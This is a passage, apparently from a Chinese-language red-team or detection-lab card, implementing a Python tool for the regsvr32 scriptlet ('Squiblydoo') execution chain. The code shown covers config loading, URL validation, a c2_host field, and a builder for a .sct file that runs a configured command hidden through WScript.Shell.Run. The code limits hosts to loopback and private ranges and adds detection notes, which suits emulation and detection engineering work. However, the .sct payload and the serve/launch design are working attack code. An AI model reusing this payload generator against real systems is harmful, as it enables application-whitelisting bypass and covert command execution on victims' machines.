    now = datetime.datetime.now(datetime.timezone.utc)
    # RFC 3339 UTC 毫秒时间戳，固定带 Z 后缀，不使用本地时区
    ts = now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{now.microsecond // 1000:03d}Z"
    line = (
        '{"ts":"' + ts + '","level":"' + level + '","component":"regsvr32check",'
        '"event":"' + _json_escape(event) + '","session_id":"","task_id":"",'
        '"rc":' + str(rc) + ',"msg":"' + _json_escape(msg[:256]) + '"'
    )
    # 可选字段按需追加，err 同样截断到 256 字符，不写 null 占位
    if err is not None:
        line += ',"err":"' + _json_escape(err[:256]) + '"'
    if remote_addr is not None:
        line += ',"remote_addr":"' + _json_escape(remote_addr[:64]) + '"'
    if bytes_count is not None:
        line += ',"bytes":' + str(int(bytes_count))
    if duration_ms is not None:
        line += ',"duration_ms":' + str(int(duration_ms))
    # 写 stderr；重定向或管道关闭导致失败时忽略，不影响业务退出码
    try:
        sys.stderr.write(line + "}\n")
        sys.stderr.flush()
    except Exception:
        pass
```

条件：见卡头前提；本段另需 Python 3.11+ 标准库与可写 `stderr`（不支持时写失败被忽略）；所有默认值仅用于隔离靶场。
检测/噪声：本段只有常量、异常类与日志函数，无文件、网络或进程行为；`emit_log` 产生 `stderr` JSON Lines（程序自产记录，非系统遥测），不写配置原文、命令正文或 `.sct` 正文。

### 2. 用法文本与命令行解析

本段实现 `USAGE` 文本、`CliOptions`、`CLI_VALUE_FLAGS`、`_need_value` 与 `parse_args`：`parse_args` 扫描 argv，识别 `--help`、六个布尔开关（`--selftest`/`--write`/`--serve`/`--launch`/`--table`/`--force`）、`--config`、`--max-requests`（0–100）、`--timeout`（1–300）与 9 个字符串字段覆盖选项；`--help` 立即返回不校验后续参数，未知参数、缺值、空值与越界按 `E_ARG(1)` 拒绝。

```python
# regsvr32_chain_check.py 第 2/12 段：用法文本与命令行解析
USAGE = """用法（仅限已授权隔离靶场）：
  python regsvr32_chain_check.py --selftest
  python regsvr32_chain_check.py --write [--mode remote|local] [--force]
  python regsvr32_chain_check.py --table
  python regsvr32_chain_check.py --serve --mode remote --max-requests 1 --timeout 30
  python regsvr32_chain_check.py --serve --launch --mode remote --max-requests 1
  python regsvr32_chain_check.py --launch --mode local --timeout 20
覆盖顺序：命令行 > CSKF_* 环境变量 > JSON 字段 > 默认值。
--serve 仅用于 remote 模式；--launch 仅支持 Windows；--table 打印 LOLBIN 对照表。
"""

@dataclass
class CliOptions:
    """命令行解析结果：动作开关、覆盖值、服务参数与交互标记。"""

    config_path: str = ""
    explicit_config: bool = False
    selftest: bool = False
    write: bool = False
    serve: bool = False
    launch: bool = False
    table: bool = False
    force: bool = False
    help: bool = False
    max_requests: int = 1
    timeout_seconds: int = 30
    values: dict[str, str] = field(default_factory=dict)

# 字符串字段的命令行开关与 JSON 字段名一一对应；local_port 单独做整数校验。
CLI_VALUE_FLAGS = {
    "--sct-file": "sct_file",
    "--sct-url": "sct_url",
    "--guid": "guid",
    "--command": "command",
    "--c2-host": "c2_host",
    "--listen-host": "listen_host",
    "--local-port": "local_port",
    "--mode": "mode",
    "--log-level": "log_level",
}

def _need_value(argv: list[str], index: int, flag: str) -> str:
    """取开关后的非空值；缺值或空串按 E_ARG(1) 拒绝。"""
    if index + 1 >= len(argv) or argv[index + 1] == "":
        raise CheckError(EXIT_ARG, "E_ARG", f"{flag} 需要非空值")
    return argv[index + 1]

def parse_args(argv: list[str]) -> CliOptions:
    """扫描 argv：识别动作开关、--help、--config 与全部覆盖选项。"""
    opts = CliOptions()
    index = 0
    while index < len(argv):
        arg = argv[index]
        # --help 立即返回，不继续校验后续参数也不接触配置
        if arg == "--help":
            opts.help = True
            return opts
        # 六个布尔开关直接写入同名属性（--table、--force 等）
        if arg in ("--selftest", "--write", "--serve", "--launch", "--table", "--force"):
            setattr(opts, arg[2:].replace("-", "_"), True)
            index += 1
            continue
        # --config 记录路径并标记显式指定，缺失时不能静默回退默认
        if arg == "--config":
            opts.config_path = _need_value(argv, index, arg)
            opts.explicit_config = True
            index += 2
            continue
        if arg == "--max-requests":
            value = _need_value(argv, index, arg)
            # 0 表示持续服务到 Ctrl+C，1–100 限定自动停止阈值
            if not DIGITS_RE.fullmatch(value) or int(value) > 100:
                raise CheckError(EXIT_ARG, "E_ARG", "--max-requests 需为 0–100")
            opts.max_requests = int(value)
            index += 2
            continue
        if arg == "--timeout":
            value = _need_value(argv, index, arg)
            # 等待上限 1–300 秒，同时约束服务等待与 regsvr32 进程等待
            if not DIGITS_RE.fullmatch(value) or not 1 <= int(value) <= 300:
                raise CheckError(EXIT_ARG, "E_ARG", "--timeout 需为 1–300 秒")
            opts.timeout_seconds = int(value)
            index += 2
            continue
        # 其余已知开关都带字符串值，写入 values 供四层合并
        if arg in CLI_VALUE_FLAGS:
            opts.values[CLI_VALUE_FLAGS[arg]] = _need_value(argv, index, arg)
            index += 2
            continue
        raise CheckError(EXIT_ARG, "E_ARG", f"未知参数：{arg}")
    return opts
```

条件：见卡头前提；`parse_args` 只解析内存中的 argv，不读环境变量、不访问文件；`--help` 可出现在任意位置并立即返回；`--max-requests` 与 `--timeout` 的数值范围在解析期校验，越界与格式错误统一退出 1（`E_ARG`）。
检测/噪声：无独立可观测行为，随主流程（配置加载或动作执行）触发；本段不写日志、不产生文件或网络访问。

### 3. 配置路径解析与严格 JSON 对象加载

本段实现 D02 第 3.2 节配置流程的一半：`resolve_config_path` 按 `--config` > `CSKF_CONFIG` > 默认 `./cskf.json` 确定配置路径与是否显式指定；`read_config_bytes` 读取配置字节并限制 1 MiB，默认路径缺失或指向目录返回 `None` 跳过文件层，显式指定缺失或为目录按 `E_ARG` 退出 1，读取被拒退出 4（`E_PERM`）；`_reject_duplicate_keys`、`_reject_json_constant` 与 `parse_json_object` 执行 UTF-8 无 BOM、非空、拒绝重复键与 `NaN`/`Infinity`、顶层必须为对象的严格解析，失败按 `E_JSON(3)` 拒绝。

```python
# regsvr32_chain_check.py 第 3/12 段：配置路径解析与严格 JSON 对象加载
def resolve_config_path(opts: CliOptions) -> tuple[str, bool]:
    """按 --config > CSKF_CONFIG > 默认路径确定配置路径与是否显式指定。"""
    # 命令行路径优先且视为显式指定
    if opts.config_path:
        return opts.config_path, True
    # 环境变量非空同样视为显式指定；空串与未设置等价
    env_path = os.environ.get("CSKF_CONFIG", "")
    if env_path:
        return env_path, True
    # 均未提供时使用默认 ./cskf.json，允许文件缺失并跳过 JSON 层
    return DEFAULT_CONFIG_PATH, False

def read_config_bytes(path: str, explicit: bool) -> bytes | None:
    """读取配置字节并限制 1 MiB；默认文件缺失返回 None，显式缺失按 E_ARG。"""
    try:
        with open(path, "rb") as handle:
            data = handle.read(MAX_CONFIG_BYTES + 1)
    except FileNotFoundError as exc:
        # 显式指定但不存在按参数错误；默认路径不存在视为未提供配置
        if explicit:
            raise CheckError(EXIT_ARG, "E_ARG", "显式配置文件不存在") from exc
        return None
    except IsADirectoryError as exc:
        if explicit:
            raise CheckError(EXIT_ARG, "E_ARG", "显式配置路径是目录") from exc
        return None
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", "配置文件读取被拒") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL",
                         f"配置文件读取失败：{exc.__class__.__name__}") from exc
    if len(data) > MAX_CONFIG_BYTES:
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件超过 1 MiB")
    return data

def _reject_duplicate_keys(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
    """object_pairs_hook：同一对象出现重复键时抛 ValueError 归 E_JSON。"""
    result: dict[str, Any] = {}
    for key, value in pairs:
        if key in result:
            raise ValueError(f"duplicate key: {key}")
        result[key] = value
    return result

def _reject_json_constant(token: str) -> Any:
    """parse_constant：拒绝 RFC 8259 之外的 NaN/Infinity/-Infinity。"""
    raise ValueError(f"非法 JSON 常量: {token}")

def parse_json_object(raw: bytes) -> dict[str, Any]:
    """把配置字节解析为 JSON 对象；任何语法/编码/结构问题归 E_JSON(3)。"""
    # UTF-8 BOM 按 D02 拒绝，避免解析游标偏移
    if raw.startswith(b"\xef\xbb\xbf"):
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件含 UTF-8 BOM")
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError as exc:
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件不是 UTF-8") from exc
    if not text.strip():
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件为空")
    try:
        # 严格模式：拒绝重复键与 NaN/Infinity，保留 JSON 语法错误
        obj = json.loads(text, object_pairs_hook=_reject_duplicate_keys,
                         parse_constant=_reject_json_constant)
    except (json.JSONDecodeError, ValueError) as exc:
        raise CheckError(EXIT_VERIFY, "E_JSON", f"JSON 非法：{exc}") from exc
    # 顶层必须是对象，数组、字符串、数字与 null 都按 E_JSON 拒绝
    if not isinstance(obj, dict):
        raise CheckError(EXIT_VERIFY, "E_JSON", "JSON 顶层不是对象")
    return obj
```

条件：见卡头前提；`open` 只读配置不修改文件；默认 `./cskf.json` 缺失跳过 JSON 层并记 WARN，显式 `--config`/`CSKF_CONFIG` 不存在或为目录退出 1，权限被拒退出 4；JSON 语法/编码/结构问题退出 3（`E_JSON`）。
检测/噪声：读取配置产生一次文件打开与读取（主机审计/EDR 上可见文件访问记录），不产生网络连接或子进程；`parse_json_object` 纯内存处理，错误消息只写异常类信息与键名，不打印配置正文；本段不写日志文件。

### 4. 配置结构、环境变量合并、本地主机与 URL 校验

本段定义校验后的运行配置 `Config`、`basename_any`（跨平台取文件名，供 URL 末段与回环路由共用）、`env_lookup`（`CSKF_<NAME>` 空值视为未设置）与 `merge_str`（命令行 > 环境变量 > JSON 字段 > 默认值，JSON 字段非字符串按 `E_VERIFY` 拒绝）；`_is_local_host` 限定回环/私网/链路本地 IP 或 `localhost`/`.test`，并显式拒绝通配 `0.0.0.0`、组播与保留地址；`parse_http_url` 校验 URL 只允许本地主机、无 `user:pass@`、无空白与引号/尖括号/反斜杠、长度 ≤512、端口合法。

```python
# regsvr32_chain_check.py 第 4/12 段：配置结构、环境变量合并、本地主机与 URL 校验
@dataclass
class Config:
    """校验后的运行配置：9 个字段与配置路径/是否加载 JSON 的标记。"""

    sct_file: str
    sct_url: str
    guid: str
    command: str
    c2_host: str
    listen_host: str
    local_port: int
    mode: str
    log_level: str
    config_path: str = DEFAULT_CONFIG_PATH
    config_loaded: bool = False

def basename_any(path: str) -> str:
    """兼容 Windows 与 POSIX 分隔符取文件名，用于构造 URL 末段与回环路由。"""
    return re.split(r"[\\/]", path.rstrip("\\/"))[-1]

def env_lookup(field_name: str, environ: dict[str, str] | None = None) -> str | None:
    """读取 CSKF_<字段名大写> 环境变量；空串视为未设置（D02 缺省不覆盖）。"""
    env = os.environ if environ is None else environ
    # 环境变量名由字段名机械转换为大写并加 CSKF_ 前缀
    value = env.get("CSKF_" + field_name.upper())
    # 空串与缺失都返回 None，让后续层（JSON/默认值）继续生效
    return value if value not in (None, "") else None

def merge_str(field_name: str, cli_values: dict[str, str],
              json_obj: dict[str, Any], default: str,
              environ: dict[str, str] | None = None) -> str:
    """按 D02 合并字符串字段：命令行 > CSKF_* > JSON 字段 > 默认值。"""
    # 命令行值优先级最高，解析阶段已保证非空
    if field_name in cli_values:
        return cli_values[field_name]
    # 其次是非空环境变量
    env_value = env_lookup(field_name, environ)
    if env_value is not None:
        return env_value
    # 再次是 JSON 字段；非字符串类型按 E_VERIFY(3) 拒绝
    if field_name in json_obj:
        value = json_obj[field_name]
        if not isinstance(value, str):
            raise CheckError(EXIT_VERIFY, "E_VERIFY", f"配置字段 {field_name} 必须是字符串")
        return value
    # 四层都未提供时使用隔离靶场默认值
    return default

def _is_local_host(host: str) -> bool:
    """检查主机为回环/私网/链路本地 IP，或 localhost 与 .test 本地域名。"""
    if not host or host.startswith(".") or host.endswith(".") or ".." in host:
        return False
    try:
        # IP 字面量直接按 ipaddress 判定，明确拒绝通配、组播与保留地址
        ip = ipaddress.ip_address(host)
        if ip.is_unspecified or ip.is_multicast or ip.is_reserved:
            return False
        return bool(ip.is_loopback or ip.is_private or ip.is_link_local)
    except ValueError:
        pass
    # 非 IP 时按主机名正则匹配，仅放行 localhost 与 .test 保留域名
    if not HOST_RE.fullmatch(host):
        return False
    lowered = host.lower()
    return lowered == "localhost" or lowered.endswith(".test")

def parse_http_url(url: str) -> urllib.parse.SplitResult:
    """解析并校验 http/https URL；仅接受本地主机、无 userinfo、长度 ≤512。

    失败按 E_ARG(1) 抛出，用于配置校验与 .sct 远程地址约束。
    """
    if not url or len(url) > 512 or any(ch.isspace() for ch in url):
        raise CheckError(EXIT_ARG, "E_ARG", "url 不能为空、含空白或超过 512 字符")
    # 禁止会破坏命令行引号或 URL 语义的字符，避免注入到 /i:"..." 参数
    if any(ch in url for ch in '"\'<>\\'):
        raise CheckError(EXIT_ARG, "E_ARG", "url 含引号、尖括号或反斜杠")
    try:
        parts = urllib.parse.urlsplit(url)
        port = parts.port
    except ValueError as exc:
        raise CheckError(EXIT_ARG, "E_ARG", "url 格式非法") from exc
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise CheckError(EXIT_ARG, "E_ARG", "url 必须是绝对 http/https 地址")
    # 拒绝 user:pass@ 形式，避免把凭据写进配置或进程命令行
    if parts.username is not None or parts.password is not None or "@" in parts.netloc:
        raise CheckError(EXIT_ARG, "E_ARG", "url 不得包含 userinfo")
    # 主机必须落在隔离靶场范围，拒绝公网域名与公网 IP
    if not _is_local_host(parts.hostname):
        raise CheckError(EXIT_ARG, "E_ARG", "url 主机必须是回环/私网地址或 .test 本地域名")
    if port is not None and not 1 <= port <= 65535:
        raise CheckError(EXIT_ARG, "E_ARG", "url 端口越界")
    return parts
```

条件：见卡头前提；`parse_http_url` 与 `_is_local_host` 只做语法和地址范围判断，不发起 DNS 解析或连接；`merge_str` 只读环境与内存 JSON，不修改环境变量；所有默认值仅指向回环。
检测/噪声：无独立可观测行为，随主流程（配置加载与动作执行）触发；不产生网络、进程或文件写入。

### 5. 端口合并、字段校验与运行配置加载

本段完成 D02 第 2、3、6 节的配置注入：`merge_port` 以四层优先级合并 `<LOCAL_PORT>`，命令行非数字与越界按 `E_ARG`、环境变量非数字与 JSON 非整数按 `E_VERIFY` 拒绝；`validate_config_values` 校验 `<SCT_FILE>` 后缀、`<GUID>` 格式、`<SCT_URL>` 与 `<C2_HOST>`/`<LOCAL_PORT>`/`<SCT_FILE>` 的绑定关系、`<COMMAND>` 单行与禁止 `<`/`]]>`、`<C2_HOST>`/`<LISTEN_HOST>` 本地性、`mode` 与 `log_level` 枚举，并把规范化后的 GUID 回写到合并结果；`load_runtime_config` 设置日志阈值、对未知字段与默认配置缺失记 WARN、输出不含命令正文的 `config.loaded` 摘要并返回 `Config`。

```python
# regsvr32_chain_check.py 第 5/12 段：端口合并、字段校验与运行配置加载
def merge_port(cli_values: dict[str, str], json_obj: dict[str, Any],
               environ: dict[str, str] | None = None) -> int:
    """按四层优先级合并 local_port；解析失败 E_VERIFY(3)，越界 E_ARG(1)。"""
    if "local_port" in cli_values:
        raw = cli_values["local_port"]
        # 命令行层：必须是纯十进制整数，格式错误归 E_ARG
        if not DIGITS_RE.fullmatch(raw):
            raise CheckError(EXIT_ARG, "E_ARG", "--local-port 必须是十进制整数")
        port = int(raw)
    else:
        env_raw = env_lookup("local_port", environ)
        if env_raw is not None:
            # 环境变量解析失败按 D02 第 3.2 节第 4 步归 E_VERIFY
            if not DIGITS_RE.fullmatch(env_raw):
                raise CheckError(EXIT_VERIFY, "E_VERIFY", "CSKF_LOCAL_PORT 必须是十进制整数")
            port = int(env_raw)
        elif "local_port" in json_obj:
            value = json_obj["local_port"]
            # bool 是 int 的子类，必须单独排除；其余非整数按类型不符归 E_VERIFY
            if isinstance(value, bool) or not isinstance(value, int):
                raise CheckError(EXIT_VERIFY, "E_VERIFY", "配置字段 local_port 必须是整数")
            port = value
        else:
            port = DEFAULT_LOCAL_PORT
    # 合并完成后统一做范围校验，越界归 E_ARG
    if not 1 <= port <= 65535:
        raise CheckError(EXIT_ARG, "E_ARG", "local_port 必须在 1–65535")
    return port

def validate_config_values(values: dict[str, Any]) -> None:
    """校验合并后的字段；失败统一按 E_ARG(1) 拒绝，不打印敏感值。"""
    sct_file = str(values["sct_file"])
    # sct_file 必须是 1–260 字符、无空字节、以 .sct 结尾的文件路径
    if (not sct_file or len(sct_file) > 260 or "\x00" in sct_file
            or not sct_file.lower().endswith(".sct")):
        raise CheckError(EXIT_ARG, "E_ARG", "sct_file 需为 1–260 字符且以 .sct 结尾")
    # guid 规范化：去掉可选花括号并转大写，失败按 E_ARG 拒绝
    values["guid"] = normalize_guid(str(values["guid"]))
    # sct_url 必须为本地 http 地址，且路径、主机、端口与本地配置一致
    sct_url = str(values["sct_url"])
    parts = parse_http_url(sct_url)
    if parts.scheme != "http":
        raise CheckError(EXIT_ARG, "E_ARG", "sct_url 本卡仅支持 http 回环测试服务")
    if parts.query or parts.fragment or "?" in sct_url or "#" in sct_url:
        raise CheckError(EXIT_ARG, "E_ARG", "sct_url 不得包含查询串或片段")
    url_path = urllib.parse.unquote(parts.path)
    # 远程 URL 末段必须与本地 .sct 文件名一致，保证回环路由与 /<FILE>.sct 对应
    if url_path != "/" + basename_any(sct_file) or not url_path.lower().endswith(".sct"):
        raise CheckError(EXIT_ARG, "E_ARG", "sct_url 路径须为 /<FILE>.sct 且与 sct_file 文件名一致")
    # <HOST> 以 <C2_HOST> 表达：URL 主机与 c2_host 必须一致（大小写不敏感）
    c2_host = str(values["c2_host"])
    if (parts.hostname or "").lower() != c2_host.lower():
        raise CheckError(EXIT_ARG, "E_ARG", "sct_url 主机须与 c2_host 一致")
    # URL 端口缺省按 80 计，须与回环监听端口一致，避免服务与目标地址错位
    effective_port = parts.port if parts.port is not None else 80
    if effective_port != int(values["local_port"]):
        raise CheckError(EXIT_ARG, "E_ARG", "sct_url 端口须与 local_port 一致")
    if not _is_local_host(c2_host):
        raise CheckError(EXIT_ARG, "E_ARG", "c2_host 必须是回环/私网地址或 .test 本地域名")
    if not _is_local_host(str(values["listen_host"])):
        raise CheckError(EXIT_ARG, "E_ARG", "listen_host 必须是回环/私网地址或 localhost/.test")
    command = str(values["command"])
    # 命令必须是单行文本；禁用 '<' 与 CDATA 结束符 ']]>' 防止破坏 XML/脚本结构
    if not command.strip() or len(command) > 512 or any(ch in command for ch in "\r\n\x00"):
        raise CheckError(EXIT_ARG, "E_ARG", "command 需为 1–512 字符单行文本")
    if "<" in command or "]]>" in command:
        raise CheckError(EXIT_ARG, "E_ARG", "command 不得包含 '<' 或 ']]>'")
    if str(values["mode"]) not in ("remote", "local"):
        raise CheckError(EXIT_ARG, "E_ARG", "mode 只能是 remote 或 local")
    if str(values["log_level"]) not in LOG_LEVELS:
        raise CheckError(EXIT_ARG, "E_ARG", "log_level 必须是 DEBUG/INFO/WARN/ERROR")

def load_runtime_config(opts: CliOptions) -> Config:
    """按 D02 加载配置：默认缺失跳过 JSON 层，显式缺失抛 E_ARG，最后输出摘要。"""
    path, explicit = resolve_config_path(opts)
    raw = read_config_bytes(path, explicit)
    config_loaded = raw is not None
    # 文件层缺失时按空对象继续，四层合并会回落到默认值
    json_obj: dict[str, Any] = parse_json_object(raw) if raw is not None else {}
    merged: dict[str, Any] = {
        "sct_file": merge_str("sct_file", opts.values, json_obj, DEFAULT_SCT_FILE),
        "sct_url": merge_str("sct_url", opts.values, json_obj, DEFAULT_SCT_URL),
        "guid": merge_str("guid", opts.values, json_obj, DEFAULT_GUID),
        "command": merge_str("command", opts.values, json_obj, DEFAULT_COMMAND),
        "c2_host": merge_str("c2_host", opts.values, json_obj, DEFAULT_C2_HOST),
        "listen_host": merge_str("listen_host", opts.values, json_obj, DEFAULT_LISTEN_HOST),
        "mode": merge_str("mode", opts.values, json_obj, DEFAULT_MODE),
        "log_level": merge_str("log_level", opts.values, json_obj, DEFAULT_LOG_LEVEL),
    }
    # local_port 在字符串字段之外单独按 uint16 合并
    merged["local_port"] = merge_port(opts.values, json_obj)
    validate_config_values(merged)
    # 校验通过后设置日志阈值；之后的未知字段/缺失 WARN 才按级别过滤
    _LOG_STATE["threshold"] = LOG_LEVELS[merged["log_level"]]
    for key in sorted(json_obj):
        if key not in KNOWN_CONFIG_FIELDS:
            # 未知字段只记字段名，不打印值，避免误放的敏感信息进日志
            emit_log("WARN", "config.unknown_field", EXIT_OK,
                     f"unknown config field ignored: {key}")
    if not config_loaded:
        emit_log("WARN", "config.default_missing", EXIT_OK,
                 "default config missing; defaults used")
    # 摘要只记录非敏感参数与命令长度，不输出完整命令行与配置原文
    emit_log("INFO", "config.loaded", EXIT_OK,
             f"config loaded: sct_file={merged['sct_file']} sct_url={merged['sct_url']} "
             f"guid={{{merged['guid']}}} mode={merged['mode']} "
             f"c2_host={merged['c2_host']} listen_host={merged['listen_host']} "
             f"local_port={merged['local_port']} log_level={merged['log_level']} "
             f"command_len={len(str(merged['command']))} "
             f"json_loaded={str(config_loaded).lower()}")
    return Config(
        sct_file=str(merged["sct_file"]),
        sct_url=str(merged["sct_url"]),
        guid=str(merged["guid"]),
        command=str(merged["command"]),
        c2_host=str(merged["c2_host"]),
        listen_host=str(merged["listen_host"]),
        local_port=int(merged["local_port"]),
        mode=str(merged["mode"]),
        log_level=str(merged["log_level"]),
        config_path=path,
        config_loaded=config_loaded,
    )
```

条件：见卡头前提；配置路径仅为回环/临时目录示例，命令行覆盖值只出现在测试命令中；`local_port` 在 JSON 中必须是整数，环境变量非数字按 `E_VERIFY`、越界按 `E_ARG`；`<SCT_URL>` 绑定 `<C2_HOST>`、`<LOCAL_PORT>` 与 `<SCT_FILE>` 文件名；合并过程只读环境与内存对象，不修改全局环境变量、不写配置文件。
检测/噪声：配置加载读取至多一个配置文件并写 `stderr` JSON Lines（`config.loaded` 及可选 WARN）；`config.unknown_field` 只含字段名，`config.loaded` 不含命令正文；无网络流量、无监听端口、无子进程。

### 6. `.sct` scriptlet 模板构造

本段实现 `normalize_guid`、`guid_braced`、`js_string` 与 `build_sct`：GUID 去掉可选花括号、校验 `8-4-4-4-12` 十六进制并转大写；`js_string` 先转义反斜杠再转义双引号，返回不含外层引号的 JScript 字符串内容；`build_sct` 按需求行模板拼出单行 XML：`<?xml version="1.0"?><scriptlet><registration classid="{<GUID>}"><script language="JScript"><![CDATA[ new ActiveXObject("WScript.Shell").Run("<COMMAND>",0,false); ]]></script></registration></scriptlet>`，其中 `<COMMAND>` 为转义后的配置命令，模板本身不含网络拉取地址。

```python
# regsvr32_chain_check.py 第 6/12 段：.sct scriptlet 模板构造
def normalize_guid(value: str) -> str:
    """规范化 GUID：去掉可选花括号、校验 8-4-4-4-12 十六进制并转大写。"""
    raw = value.strip()
    # 模板写作 classid="{<GUID>}"，配置允许带或不带花括号
    if raw.startswith("{") and raw.endswith("}"):
        raw = raw[1:-1]
    if not GUID_RE.fullmatch(raw):
        raise CheckError(EXIT_ARG, "E_ARG", "guid 需为 8-4-4-4-12 十六进制 GUID")
    return raw.upper()

def guid_braced(guid: str) -> str:
    """把规范化 GUID 包装成 Windows classid 花括号形式。"""
    return "{" + guid + "}"

def js_string(text: str) -> str:
    """按 JScript 双引号字符串规则转义反斜杠与双引号，返回不含外层引号的内容。

    命令在配置校验阶段已限定为单行且不含控制字符；反斜杠必须先于引号替换，
    否则会破坏刚插入的转义符。
    """
    return text.replace("\\", "\\\\").replace('"', '\\"')

def build_sct(cfg: Config) -> str:
    """生成自编 .sct scriptlet 模板（单行 XML + JScript CDATA）。

    结构：scriptlet → registration classid="{<GUID>}" → script language="JScript"
    → CDATA 中 new ActiveXObject("WScript.Shell").Run("<COMMAND>",0,false)。
    不含网络拉取代码，URL 由 regsvr32 的 /i: 参数传入并由 scrobj.dll 解析。
    """
    escaped_command = js_string(cfg.command)
    classid = guid_braced(cfg.guid)
    # 逐段拼接固定 XML 骨架与转义后的命令，CDATA 内无需再做 XML 字符转义
    return (
        '<?xml version="1.0"?>'
        "<scriptlet>"
        f'<registration classid="{classid}">'
        '<script language="JScript">'
        '<![CDATA[ new ActiveXObject("WScript.Shell").Run("'
        + escaped_command
        + '",0,false); ]]>'
        "</script>"
        "</registration>"
        "</scriptlet>"
    )
```

条件：见卡头前提；`build_sct` 只做纯内存字符串拼接，不读写文件、不发起网络请求；输入命令已通过 `validate_config_values` 的单行、无 `<`、无 `]]>` 约束；GUID 仅作测试值。
检测/噪声：无独立可观测行为，随主流程（`--write`、回环服务或 `regsvr32.exe` 启动）触发；生成的 `.sct` 文本在写入磁盘时产生文件事件，在运行时以内存特征与 `scrobj.dll` 加载事件被观测。

### 7. `.sct` 静态解析与安全校验

本段用标准库 `xml.etree.ElementTree` 解析 `.sct`：`parse_sct` 先拒绝 `DOCTYPE`/`ENTITY` 声明与畸形 XML，再要求根元素为 `scriptlet`、唯一子元素为 `registration`、`registration` 下唯一子元素为 `script`，取出 `classid`、`language` 与脚本正文；`validate_sct_text` 追加 64 KiB 上限、XML 声明位于首字节、保留 CDATA 包裹、`classid` 与规范化 GUID 一致、`language` 为 `JScript`、包含 `new ActiveXObject("WScript.Shell").Run(` 且内嵌转义后的配置命令、脚本不含 `http://`/`https://`、无残留 `<PLACEHOLDER>` 等检查，失败统一按 `E_VERIFY(3)` 拒绝。

```python
# regsvr32_chain_check.py 第 7/12 段：.sct 静态解析与安全校验
@dataclass
class SctReport:
    """解析后的 .sct 摘要：根元素、registration classid、脚本语言与正文。"""

    root_tag: str
    classid: str
    language: str
    script_text: str
    script_bytes: int

def _local_name(tag: str) -> str:
    """去掉 ElementTree 标签的命名空间前缀，仅保留本地名。"""
    return tag.rsplit("}", 1)[-1]

def parse_sct(text: str) -> SctReport:
    """解析 .sct XML 并提取 scriptlet/registration/script 结构；失败归 E_VERIFY(3)。"""
    lowered = text.lower()
    # 拒绝 DOCTYPE 与 ENTITY 声明，避免外部实体展开并保持模板结构扁平
    if "<!doctype" in lowered or "<!entity" in lowered:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 不允许 DOCTYPE/ENTITY 声明")
    try:
        root = ET.fromstring(text)
    except ET.ParseError as exc:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct XML 解析失败") from exc
    # 根元素必须是 scriptlet，且只能包含一个 registration 子元素
    if _local_name(root.tag) != "scriptlet":
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 根元素必须为 scriptlet")
    children = [_local_name(el.tag) for el in list(root)]
    if children != ["registration"]:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 需要且只能有一个 registration")
    registration = list(root)[0]
    classid = (registration.get("classid") or "").strip()
    # registration 下只能有一个 script 子元素，语言属性与正文由调用方校验
    script_children = list(registration)
    if len(script_children) != 1 or _local_name(script_children[0].tag) != "script":
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "registration 下需要且只能有一个 script")
    script_el = script_children[0]
    language = (script_el.get("language") or "").strip()
    script_text = script_el.text or ""
    if not script_text.strip():
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "script 正文为空")
    return SctReport(
        root_tag=_local_name(root.tag),
        classid=classid,
        language=language,
        script_text=script_text,
        script_bytes=len(script_text.encode("utf-8")),
    )

def validate_sct_text(text: str, cfg: Config) -> SctReport:
    """校验生成的 .sct 与配置一致：XML 声明、CDATA、GUID、JScript 调用与无残留占位符。"""
    if len(text.encode("utf-8")) > MAX_SCT_BYTES:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 超过 64 KiB 上限")
    # XML 声明必须位于首字节，避免解析器/宿主因 BOM 或前导空白行为不一致
    if not text.startswith('<?xml version="1.0"?>'):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 必须以 XML 声明开头")
    # 固定模板必须保留 CDATA 包裹，防止脚本被当作标记解析
    if "<![CDATA[" not in text or "]]>" not in text:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 脚本必须位于 CDATA 段内")
    report = parse_sct(text)
    # classid 大小写不敏感比较，与规范化后的 GUID 花括号形式一致
    if report.classid.lower() != guid_braced(cfg.guid).lower():
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct classid 与 guid 不一致")
    if report.language.lower() != "jscript":
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct script language 必须为 JScript")
    # 模板必须调用 WScript.Shell.Run，且内嵌转义后的配置命令
    if 'new ActiveXObject("WScript.Shell").Run(' not in report.script_text:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 缺少 WScript.Shell.Run 调用")
    expected_call = f'Run("{js_string(cfg.command)}",0,false);'
    if expected_call not in report.script_text:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 内嵌命令与配置不一致")
    # 本地 scriptlet 模板不做网络拉取；URL 只通过 regsvr32 /i: 参数提供
    lowered_script = report.script_text.lower()
    if "http://" in lowered_script or "https://" in lowered_script:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct script 不得包含网络拉取地址")
    # 残留占位符说明生成阶段漏替换，按校验失败拒绝
    if PLACEHOLDER_RE.search(text):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 残留占位符")
    return report
```

条件：见卡头前提；解析只读取传入的字符串，不访问磁盘与网络；仅接受单 `registration`/单 `script` 的固定模板，不接受外部实体、`DOCTYPE` 或含 `http(s)://` 的脚本正文。
检测/噪声：无独立系统行为，随主流程触发；校验失败经 `main` 写 `fatal` 日志（`E_VERIFY`）并以退出码 3 结束，不写 `.sct`、不启动 `regsvr32.exe`。

### 8. LOLBIN 对照目录与 Markdown 渲染

